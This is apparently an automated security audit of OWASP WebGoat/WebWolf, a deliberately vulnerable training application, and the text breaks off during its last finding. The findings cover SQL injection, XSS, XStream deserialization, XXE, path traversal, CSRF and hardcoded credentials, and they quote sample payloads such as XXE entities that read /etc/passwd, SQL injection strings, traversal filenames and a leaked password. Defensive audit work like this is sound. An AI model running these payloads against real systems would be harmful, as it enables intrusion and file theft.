### [LOW] Reflected database error message inside HTML response

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89`
- **CWE**: CWE-79
- **Evidence**:
```
        } catch (SQLException e) {
          return failed(this)
              .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
              .build();
        }

      } catch (Exception e) {
        return failed(this)
            .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
            .build();
      }
```
- **Explanation**: The raw exception message — which for a JDBC driver commonly includes fragments of the malformed SQL, i.e. attacker input — is concatenated into an HTML snippet returned to the client without encoding. When the injected input triggers a syntax error, the attacker's payload is echoed back inside the rendered HTML, which can be used to break out of the `<span>` and inject script/HTML (XSS) in addition to leaking internal schema/driver information that aids further exploitation. The same pattern appears in the generic `catch (Exception e)` handler at line 95.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [CRITICAL] SQL Injection via unparameterized query concatenation (`name`, `auth_tan`)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
- **Evidence**:
```java
    protected AttackResult injectableQueryIntegrity(String name, String auth_tan) {
      StringBuilder output = new StringBuilder();
      String queryInjection =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
      try (Connection connection = dataSource.getConnection()) {
        ...
        Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
        SqlInjectionLesson8.log(connection, queryInjection);
        statement.execute(queryInjection);
```
- **Explanation**: Both `name` and `auth_tan` come straight from `@RequestParam` (line 44) and are concatenated into the SQL string that is handed to `Statement.execute()`. No `PreparedStatement`, no escaping, no validation. An attacker can break out of the quoted literal (e.g. `name=John' AND 1=1 -- ` or a payload such as `x'; UPDATE employees SET salary=... -- ` where the driver permits it) and control arbitrary parts of the statement. Because the statement is executed inside an explicit transaction that is `commit()`ted on line 72 when the success condition is met, injected data-modifying statements can be persisted, not just read. Impact: full read/modify of the `employees` table, authentication/bypass of the intended lesson logic (the salary-comparison check on lines 69-70 can be satisfied by injected data), and, depending on the JDBC driver/DB user privileges, file read/write or OS command execution (`CALL java.lang.Runtime...`, `CREATE ALIAS`), i.e. complete database and potentially host compromise.

### [MEDIUM] Reflected XSS through raw SQL error message echoed into lesson output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-79
- **Evidence**:
```java
      } catch (SQLException e) {
        return failed(this)
            .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
            .build();
      }
```
- **Explanation**: The `AttackResult` `output` is rendered as HTML in the lesson page. When the injected SQL is malformed, HSQLDB error messages commonly embed fragments of the offending statement/input (e.g. `unexpected token: <script>...`, "data exception ... value too long"). Since `name`/`auth_tan` are attacker-controlled, an attacker can craft input that survives into `e.getMessage()` and is emitted unescaped inside an HTML response, yielding reflected cross-scripting. This allows session/cookie theft, CSRF-style actions against the authenticated WebGoat user, or defacement of the lesson page. The fix is to HTML-encode the message (or return it as plain text / do not echo driver error text to the client).

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Unrestricted Deserialization of User Input with XStream (Remote Code Execution)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
    XStream xstream = new XStream();
    xstream.setClassLoader(Contact.class.getClassLoader());
    xstream.alias("contact", ContactImpl.class);
    xstream.ignoreUnknownElements();
    Contact contact = null;

    try {
      if (!StringUtils.isEmpty(payload)) {
        payload =
            payload
                .replace("+", "")
                .replace("\r", "")
                .replace("\n", "")
                .replace("> ", ">")
                .replace(" <", "<");
      }
      contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The raw HTTP request parameter `payload` is handed directly to `XStream.fromXML()` on a default-constructed `XStream` instance with **no type hierarchy allow-list / no `XStream.addPermission` or `setupDefaultSecurity` call**. XStream reflectively instantiates whatever class is named in the XML and populates its fields from attacker-controlled child elements, so any class reachable on the classpath can be used as a gadget (the classic `<dynamic-proxy>` / `EventHandler` chain referenced in the inline comment, CVE-2013-7285, as well as `ProcessBuilder`, `javax.script`, JDBC/`Runtime` chains). An unauthenticated attacker posts a crafted XML body to `/VulnerableComponents/attack1` and achieves arbitrary code execution in the JVM with the privileges of the web application. Note that `setClassLoader(Contact.class.getClassLoader())` only changes the class *resolution* class loader — it is **not** a security restriction and does not limit which types may be deserialized. Likewise, the character-stripping "sanitization" of `payload` only removes `+`, CR, LF and a couple of spacing patterns and provides no protection against a crafted XML payload (the attacker can simply avoid those characters), and `ignoreUnknownElements()` silently discards the unknown elements that would otherwise cause a failure.

### [LOW] Sensitive Exception Details Reflected to the Client
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:44`
- **CWE**: CWE-209
- **Evidence**:
```java
    } catch (Exception ex) {
      return failed(this).feedback("vulnerable-components.close").output(ex.getMessage()).build();
    }
```
- **Explanation**: Any exception thrown while deserializing the attacker-supplied XML — including XStream's conversion/conversion-exception messages, `ConversionException` class names, and `SecurityException`/`ForwardingException` text from the mapping framework — is echoed verbatim into the HTTP response body. This gives an attacker a reliable oracle for enumerating classes, converters and internal object graphs on the classpath (useful for confirming a gadget chain before weaponizing it) and can leak file paths or internal state embedded in exception messages. Line 56 (`output(e.getMessage())`) has the same behaviour for the second try-block.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected Cross-Site Scripting via unsanitized `field1` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
    @GetMapping("/CrossSiteScripting/attack5a")
    @ResponseBody
    public AttackResult completed(
        @RequestParam Integer QTY1,
        @RequestParam Integer QTY2,
        @RequestParam Integer QTY3,
        @RequestParam Integer QTY4,
        @RequestParam String field1,
        @RequestParam String field2) {
...
      StringBuilder cart = new StringBuilder();
      cart.append("Thank you for shopping at WebGoat. <br />Your support is appreciated<hr />");
      cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
      if (XSS_PATTERN.test(field1)) {
        ...
        return success(this)
            .feedback("xss-reflected-5a-success-console")
            .output(cart.toString())
            .build();
      } else {
        userSessionData.setValue("xss-reflected1-complete", "false");
        return failed(this).feedback("xss-reflected-5a-failure").output(cart.toString()).build();
      }
```
- **Explanation**: The `field1` request parameter is concatenated directly into the HTML fragment stored in `cart` and then handed back to the client in the `output` field of the `AttackResult` JSON, which the lesson front-end injects into the DOM. No encoding (HTML/attribute/context-aware), sanitization, or `Content-Security-Policy` enforcement is applied anywhere along the path. An attacker can craft a link such as `/webgoat/CrossSiteScripting/attack5a?QTY1=1&QTY2=1&QTY3=1&QTY4=1&field1=<img src=x onerror=...>&field2=x`, and the payload is rendered and executed in the victim's browser in the context of the WebGoat application. Because the payload runs with the victim's session, the attacker can steal cookies/session tokens, perform authenticated actions as the victim, deface the page, or phish credentials.

  The blacklist check (`XSS_PATTERN`) does **not** mitigate this: it only inspects the value to decide which feedback message to return, and the same unsanitized `cart` (including `field1`) is emitted on **both** the success and the failure branches (lines 79, 84 and 89). Moreover the regex only matches literal `<script>console.log(`/`<script>alert(` sequences, so countless non-`<script>` payloads (`<img onerror=...>`, `<svg onload=...>`, `<iframe src=javascript:...>`, event-handler attributes, etc.) bypass it while still being rendered verbatim.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [MEDIUM] Path traversal via unsanitised username in file write path

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:56`
- **CWE**: CWE-22
- **Evidence**:
```java
  private void createSecretFileWithRandomContents(WebGoatUser user) {
    var fileContents = "WebGoat 8.0 rocks... (" + randomAlphabetic(10) + ")";
    userToFileContents.put(user, fileContents);
    File targetDirectory = new File(webGoatHomeDirectory, "/XXE/" + user.getUsername());
    if (!targetDirectory.exists()) {
      targetDirectory.mkdirs();
    }
    try {
      Files.writeString(new File(targetDirectory, "secret.txt").toPath(), fileContents, UTF_8);
```
- **Explanation**: The authenticated user's username is taken straight from the `WebGoatUser` principal (set at self‑registration, where no character restrictions are enforced) and concatenated into a filesystem path without any canonicalisation or containment check against `webGoatHomeDirectory`. Because `java.io.File(parent, child)` only joins the two strings, a username such as `../../../../tmp/pwn` or `../../../var/www/html/x` makes `targetDirectory` resolve outside the per‑user data directory. `initialize(user)` is invoked automatically when the lesson is started, so the attacker only has to register/open the lesson to trigger it. The impact is arbitrary directory creation plus write/overwrite of a file named `secret.txt` anywhere the application process has write access (e.g. destroying another user's data, planting a predictable file in a directory that is later served/processed, or probing the filesystem layout via the resulting exceptions surfaced through `failed(...).output(e.toString())`). The fix is to canonicalise the resolved path and verify it starts with the canonical `webGoatHomeDirectory`, and/or restrict usernames to `[A-Za-z0-9_-]`.

### [LOW] Assignment success check passes on empty secret (`contains("")` is always true)

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:71`
- **CWE**: CWE-863
- **Evidence**:
```java
    var fileContentsForUser = userToFileContents.getOrDefault(user, "");

    // Solution is posted by the user as a separate comment
    if (commentStr.contains(fileContentsForUser)) {
      return success(this).build();
    }
```
- **Explanation**: The "solution reached" verdict is decided purely by a substring test against the cached secret. When the map has no entry for the current principal — which is the case for any request that arrives before `initialize()` has run (the endpoint is a plain `@PostMapping` reachable directly by POSTing to `/xxe/blind`, not gated by lesson state) — `getOrDefault` yields `""`, and `commentStr.contains("")` is unconditionally `true`. An authenticated attacker can therefore POST any body to `/xxe/blind` and immediately receive a successful `AttackResult`, bypassing the intended authorization/state precondition of the exercise. Storing the secret in a non-thread-safe `HashMap` keyed by a mutable user object (which can also miss on identity mismatch after re-authentication) widens the window in which this trivially-true condition applies. The check should require a non-empty secret and an explicit "lesson initialized" state.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection in `parseXml`

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68`
- **CWE**: CWE-611
- **Evidence**:
```java
  protected Comment parseXml(String xml, boolean securityEnabled)
      throws XMLStreamException, JAXBException {
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
  }
```
- **Explanation**: The XML document that is handed to `parseXml` is fully attacker-controlled (the raw request body of the comment-posting endpoint), and it is parsed by a `XMLInputFactory` obtained with `newInstance()`. By default the StAX implementation resolves external general/parameter entities and permits external DTD access, so a payload such as

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<comment><comment>xxe</comment></comment>
```

causes the entity to be resolved and its content unmarshalled into the returned `Comment`, which the controller then echoes/stores back to the user. An attacker can therefore read arbitrary files reachable by the JVM (`file://`), perform server-side request forgery against internal services (`http://`, cloud metadata endpoints), and in some configurations achieve denial of service with an entity loop. The only protection is the `securityEnabled` flag, i.e. the insecure code path is a supported runtime configuration (`// TODO fix me disabled for now.`), so any caller passing `false` — or any future refactoring that forgets the flag — exposes the flaw. Mitigation must be unconditional: disable DTDs/external entities (`IS_SUPPORTING_EXTERNAL_ENTITIES=false`, `SUPPORT_DTD=false`, `ACCESS_EXTERNAL_DTD=""`) or reject DTDs entirely.

### [MEDIUM] Incomplete parser hardening allows entity-expansion (billion laughs) denial of service

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:74`
- **CWE**: CWE-776
- **Evidence**:
```java
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }
```
- **Explanation**: Even on the "secure" branch the parser still supports DTDs and internal entity expansion; only *external* DTD/Schema access is blocked. `XMLInputFactory.IS_SUPPORTING_EXTERNAL_ENTITIES` and `XMLInputFactory.SUPPORT_DTD` are never set to `false`, so a request body containing nested internal entities (classic billion-laughs / quadratic blowup, or a simple `<a>`/`<b>` recursion bomb) is expanded in memory before JAXB reads the single `<comment>` element. Because this is reachable unauthenticated-ish from the comment endpoint and the resulting DOM/String is buffered in the JVM, one small request can exhaust heap and crash the application — a real DoS regardless of whether file disclosure is blocked. The fix is to set `SUPPORT_DTD=false` (and `IS_SUPPORTING_EXTERNAL_ENTITIES=false`) in every code path, not only when the flag is enabled.

### [LOW] Inconsistent map key type in `addComment` breaks per-user comment isolation semantics

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:91`
- **CWE**: CWE-807
- **Evidence**:
```java
    } else {
      var comments = userComments.getOrDefault(user.getUsername(), new Comments());
      comments.add(comment);
      userComments.put(user, comments);
    }
```
- **Explanation**: `userComments` is keyed by `WebGoatUser` objects and is read back in `getComments()` with `userComments.get(user)`, but the write path looks the bucket up with `user.getUsername()` (a `String`). The lookup can therefore never hit an existing entry, so a brand-new list is allocated on every non-public comment and immediately `put` over the user's previous bucket. All of the user's previously stored private comments are silently discarded, and any code path that later "fixes" the read side by falling back to username-based lookup would let one account's non-public comments be exposed to another account with the same username (accounts are not unique-keyed by username alone — the `WebGoatUser` value also carries authority/password). Mixed-type keys on an access-control-scoped cache are a concrete authorization/data-confidentiality weakness; the key type must be consistent (e.g. always `user`) for both read and write.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection in Content-Type assignment endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:58`
- **CWE**: CWE-611
- **Evidence**:
```java
    if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
      try {
        Comment comment = comments.parseXml(commentStr, false);
        comments.addComment(comment, user, false);
```
- **Explanation**: The request body is parsed as XML whenever the client-supplied `Content-Type` header contains `application/xml` (a `contains()` check also matches values such as `application/xml; charset=UTF-8` or `text/xml`-style variants used by the attacker). The parser is invoked with `parseXml(commentStr, false)`, i.e. without disabling external entity resolution, and the attacker fully controls both the document and the header that selects the XML code path. An attacker posts a body such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><Comment><text>&xxe;</text></Comment>`, causing the server to resolve the external/entity reference and return the contents of arbitrary files readable by the JVM process (`/etc/passwd`, `WEB-INF/web.xml`, keystore files, cloud credential files). `SYSTEM "http://internal-host:port/"` payloads also turn the endpoint into a server-side request forgery primitive against internal services, and entity-based/parameter-entity tricks can be used for denial of service (e.g. billion laughs). Impact: local file disclosure, internal network scanning/SSRF, credential theft, and DoS.

### [MEDIUM] Verbose exception stack trace disclosed to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66`
- **CWE**: CWE-209
- **Evidence**:
```java
      } catch (Exception e) {
        String error = ExceptionUtils.getStackTrace(e);
        attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
      }
```
- **Explanation**: Any exception raised while parsing the attacker-supplied XML (or adding the comment) is fully serialized with `ExceptionUtils.getStackTrace` and echoed back verbatim in the HTTP response. This leaks internal class/package names, the XML parser and library implementations in use, absolute filesystem paths of the deployment, and the fragment of the malformed document that failed — precisely the reconnaissance data an attacker needs to craft working XXE, deserialization or path-traversal payloads and to target version-specific CVEs. Impact: information disclosure that materially aids further attacks.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [CRITICAL] XML External Entity (XXE) injection in `/xxe/simple`

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
  public AttackResult createNewComment(
      @RequestBody String commentStr, @CurrentUser WebGoatUser user) {
    String error = "";
    try {
      var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts a completely attacker-controlled raw HTTP body (`consumes = ALL_VALUE`) and hands it directly to `comments.parseXml(...)` with the "safe"/restrictive flag disabled (`false`). The parsing is performed with an XML factory that resolves external entities — the lesson is only solvable by injecting a `SYSTEM "file:/..."` entity whose content is reflected into `comment.getText()` (see `checkSolution`, which only succeeds when server-side directory names such as `usr`, `etc`, `var` appear in the parsed text). An attacker can therefore submit:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<comment><text>&xxe;</text></comment>
```

to read arbitrary files from the server's filesystem, and use parameter/external DTD entities (`<!ENTITY % ...>` with a `http://` or `netdoc://` system URI) to force the server to issue requests to internal hosts, i.e. Server-Side Request Forgery against internal services and cloud metadata endpoints. Because the parsed value is echoed back in the lesson response, exfiltration is direct and one-way. Impact: full local file disclosure and internal network probing/SSRF. Mitigation: disable DTDs and external entity resolution (`XMLConstants.FEATURE_SECURE_PROCESSING`, `disallow-doctype-decl=true`, `setExpandEntityReferences(false)`, `ACCESS_EXTERNAL_DTD/STYLESHEET=""`) unconditionally.

### [LOW] Verbose exception stack traces returned to the client

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```java
    } catch (Exception e) {
      error = ExceptionUtils.getStackTrace(e);
    }
    return failed(this).output(error).build();
```
- **Explanation**: Any exception raised while parsing attacker-supplied XML is fully serialized (`ExceptionUtils.getStackTrace`) and rendered into the JSON response. An attacker can deliberately submit malformed XML, DTDs referencing non-existent paths/hosts, or oversized payloads to make the parser throw, and thereby enumerate internal class names, file-system paths, XML parser/library versions and the underlying XML implementation details. This information materially assists further exploitation (targeted XXE paths, known parser CVEs) and constitutes information exposure through error messages. Mitigation: return a generic error message to the caller and log the stack trace server-side only.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [CRITICAL] Path traversal in multipart upload filename allows arbitrary file write/delete
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
      var destinationDir = new File(fileLocation, username);
      destinationDir.mkdirs();
      // DO NOT use multipartFile.transferTo(), see
      // https://stackoverflow.com/questions/60336929/java-nio-file-nosuchfileexception-when-file-transferto-is-called
      try (InputStream is = multipartFile.getInputStream()) {
        var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
        Files.deleteIfExists(destinationFile);
        Files.copy(is, destinationFile);
      }
```
- **Explanation**: `multipartFile.getOriginalFilename()` is taken verbatim from the client-controlled `Content-Disposition: filename=...` part of the multipart request and is passed to `Path.resolve()`. `resolve()` performs **no** normalization or containment check: an absolute filename (e.g. `/opt/webgoat/data/../..`) or a relative traversal sequence (`../../../../etc/cron.d/x`, `..\..\..\Windows\...`) is appended directly to the intended per-user directory, so the resolved target can leave `fileLocation` entirely. Because the code first calls `Files.deleteIfExists(destinationFile)` and then `Files.copy(...)`, an authenticated user (any WebWolf account) gains:
  * **arbitrary file overwrite/write** of any path the JVM process can write (e.g. dropping a JSP/class into a web-accessible or autoloader directory, overwriting configuration or startup scripts) → typically remote code execution;
  * **arbitrary file deletion** of any writable path (denial of service, removal of application data/configuration).
  No filename sanitization (`StringUtils.getFilename`, `Paths.get(...).normalize().startsWith(destinationDir)`) is performed, so the flaw is trivially exploitable with a raw multipart request.

### [LOW] File server storage location disclosed to unauthenticated callers
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:63`
- **CWE**: CWE-200
- **Evidence**:
```java
  @RequestMapping(
      path = "/file-server-location",
      consumes = ALL_VALUE,
      produces = MediaType.TEXT_PLAIN_VALUE)
  @ResponseBody
  public String getFileLocation() {
    return fileLocation;
  }
```
- **Explanation**: This handler returns the server-side absolute filesystem path used as the upload root, with no authorization or ownership check of its own (and it accepts any HTTP method via `@RequestMapping`). An attacker who can reach the endpoint learns the exact storage location, which is a valuable primitive for the traversal/arbitrary-write flaw above (it reveals the prefix that must be escaped, and whether the directory is web-exposed). Combined with the traversal write, it enables precise targeting of files outside the sandbox directory.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] CSRF protection disabled for the entire WebWolf application
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```java
      .csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is switched off globally while the application still relies on cookie-based session authentication (`formLogin`, `oauth2Login`, `WEBWOLFSESSION` cookie). Because Spring Security no longer emits or validates a `X-CSRF-TOKEN`/`_csrf` parameter, every state-changing endpoint (form login, logout, `/files`, `/requests`, and any authenticated POST/PUT/DELETE controllers) accepts requests that are only guarded by the presence of the session cookie. An attacker can host a page containing an auto-submitting `<form action="https://victim-webwolf/...">` (or an `<img>`/`fetch` with `credentials: 'include'`) and, when a logged-in user visits it, the browser silently attaches the session cookie and executes the forged request with the victim's privileges. This also enables login CSRF (attacker forces the victim's browser into an attacker-chosen session) and, combined with the unauthenticated endpoints below, allows cross-site creation of files/requests. Severity is raised because the whole application surface is affected, not a single endpoint.

### [HIGH] Plaintext password storage via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-256
- **Evidence**:
```java
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: Registering `NoOpPasswordEncoder` as the global `PasswordEncoder` bean makes Spring Security compare the submitted password against the stored credential using a plain string equality check, which means user passwords are persisted (and effectively handled) in cleartext. Any disclosure of the WebWolf backing store — database dump, backup file, SQL injection elsewhere in the app, a leaked admin export, or reading the in-memory user list — immediately yields usable credentials, which are then typically reused by victims across other services (credential stuffing / password reuse). It additionally defeats password-change policies and makes offline cracking unnecessary once storage is compromised. A memory-hard hashing algorithm (`BCryptPasswordEncoder`, `Argon2PasswordEncoder`, or `PBKDF2` via `DelegatingPasswordEncoder`) must be used instead.

### [HIGH] Unauthenticated access to sensitive endpoints (/files/**, /fileupload/**, /PasswordReset/**, POST /files, POST /requests)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37`
- **CWE**: CWE-306
- **Evidence**:
```java
            auth.requestMatchers(
                    HttpMethod.GET,
                    "/fileupload/**",
                    "/files/**",
                    "/landing/**",
                    "/PasswordReset/**")
                .permitAll();
            auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: The filter chain explicitly whitelists anonymous access to the file retrieval path (`/files/**`), the upload-related paths (`/fileupload/**`, `POST /files`), the password-reset workflow (`/PasswordReset/**`) and the request-creation endpoint (`POST /requests`). Consequently any unauthenticated remote attacker can (1) enumerate/download objects served by `/files/**`, which is the same handler used for stored user uploads — enabling access to other users' or lessons' data and, if the handler resolves user-supplied names against the filesystem, unauthenticated path traversal/arbitrary file read; (2) upload content and create request objects without ever authenticating, allowing unbounded resource consumption, hosting of malicious payloads for phishing/malware distribution from a trusted domain, and log/queue flooding. Because CSRF is also disabled globally, these anonymous-write endpoints can additionally be driven cross-site from a victim's browser. Authorization should be enforced (e.g. `.authenticated()` plus an ownership check in the controller) and only the genuinely public landing/upload form paths should be `permitAll()`.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [HIGH] Sensitive Actuator endpoints (env, configprops, health details) exposed on the web
- **File**: `src/main/resources/application-webgoat.properties:80`
- **CWE**: CWE-200
- **Evidence**:
```
management.health.db.enabled=true
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The application publishes `/actuator/env`, `/actuator/configprops` and a health endpoint that always renders full details. No access restriction is configured alongside this. Any unauthenticated client that can reach the management surface can enumerate the whole Spring `Environment`: JVM/system properties, all environment variables (including `WEBGOAT_KEYSTORE_PASSWORD`, `WEBGOAT_OAUTH_CLIENTSECRET`, `WEBGOAT_HOST`, context path), the HSQLDB JDBC URL and file location, the Flyway/JPA settings, and bean properties from `/configprops`. Health `show-details=always` additionally leaks database version/connection info, disk space and custom component states. This gives an attacker a complete map of the deployment (secrets that survive masking heuristics, filesystem paths, internal host/port of WebWolf at `127.0.0.1:9090`) and is a well-known stepping stone to further compromise (e.g. Jolokia/H2-console/refresh style chains).

### [HIGH] Hard-coded TLS keystore password and keystore shipped in the artifact
- **File**: `src/main/resources/application-webgoat.properties:13`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store=${WEBGOAT_KEYSTORE:classpath:goatkeystore.pkcs12}
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
server.ssl.key-alias=${WEBGOAT_KEY_ALIAS:goat}
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: The PKCS#12 keystore containing the server's private key is packaged inside the application (`classpath:goatkeystore.pkcs12`) and its password defaults to the well-known value `password`. Anyone who obtains the distributed JAR/Docker image (or who simply tries the default credential) can extract the private key and certificate, then impersonate the server for a man-in-the-middle attack against any deployment that forgets to override `WEBGOAT_KEYSTORE_PASSWORD`, decrypt/forge TLS sessions, or reuse the key on other systems. The key is also almost certainly self-signed with a static subject, so browser warnings get trained away and the "secure" channel provides no real identity guarantee.

### [MEDIUM] TLS disabled by default and application URLs advertised over cleartext HTTP
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
...
webgoat.url=http://${webgoat.host}:${server.port}${server.servlet.context-path}
webgoat.mail.url=http://127.0.0.1:${server.port}${server.servlet.context-path}/mail
webwolf.url=http://${webwolf.host}:${webwolf.port}${webwolf.context}
```
- **Explanation**: The default configuration serves the application, the login form, session cookies (`JSESSIONID`), lesson data and the WebWolf integration over plain HTTP. An attacker on the same network path (Wi-Fi, shared Docker network, compromised proxy/segment) can sniff credentials and session tokens, and actively rewrite responses (the app is fully state-mutating via forms). Because `webgoat.url`/`webwolf.url` are also built with the `http://` scheme, redirects and generated links keep steering users back to the unencrypted channel even if TLS is later enabled.

### [MEDIUM] Stack traces returned to the client on every error
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
spring.web.error.path=/error.html
```
- **Explanation**: `include-stacktrace=always` forces Spring Boot to serialize the full Java stack trace (framework versions, class/package layout, JDBC and ORM internals, argument values in some encoders) into the HTTP error response for *every* exception, including those triggered by malformed or hostile input. This hands an attacker a free internal blueprint of the codebase and library versions to target for deserialization, SpEL/EL or known-CVE attacks, and can leak fragments of query strings and file paths that would otherwise never leave the server.

### [LOW] Hard-coded default OAuth2 client credentials
- **File**: `src/main/resources/application-webgoat.properties:84`
- **CWE**: CWE-798
- **Evidence**:
```
spring.security.oauth2.client.registration.github.client-id=${WEBGOAT_OAUTH_CLIENTID:dummy}
spring.security.oauth2.client.registration.github.client-secret=${WEBGOAT_OAUTH_CLIENTSECRET:dummy}
```
- **Explanation**: The GitHub registration falls back to the literal `dummy`/`dummy` pair when the environment variables are unset. Deployments that appear to have OAuth "enabled" then run with credentials that are identical in every instance; an attacker who knows the redirect URI/registration can craft flows against a target still using the defaults (e.g. forcing a failed/aborted authorization to obtain predictable state or error output), and the real secret is trivially guessable in any environment where an operator copies the defaults to production. Combined with the exposed `/actuator/configprops` endpoint above, the configured values are also readable remotely.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials embedded in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
function login(user) {
    $.ajax({
        type: 'POST',
        url: 'JWT/refresh/login',
        contentType: "application/json",
        data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
    }).success(
```
- **Explanation**: The password `bm5nhSkxCXZkKRy4` is compiled into the browser-side script and is served verbatim to anyone who requests `jwt-refresh.js` (it can also be read from the browser dev-tools network tab or by calling `JWT/refresh/login` directly with any username). An attacker therefore obtains a valid set of JWT credentials without needing to crack or phish anything: they can POST `{"user":"Jerry","password":"bm5nhSkxCXZkKRy4"}` to `JWT/refresh/login` and receive a legitimate `access_token` / `refresh_token` pair, then call protected endpoints with `Authorization: Bearer <token>`. Because the secret is a shared, non-rotatable static credential, revoking access requires a client redeploy and all users share the same trust root, so one leaked token cannot be distinguished from a legitimate one.

### [MEDIUM] JWTs persisted in localStorage (readable by any injected script)
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13`
- **CWE**: CWE-922
- **Evidence**:
```
        function (response) {
            localStorage.setItem('access_token', response['access_token']);
            localStorage.setItem('refresh_token', response['refresh_token']);
        }
```
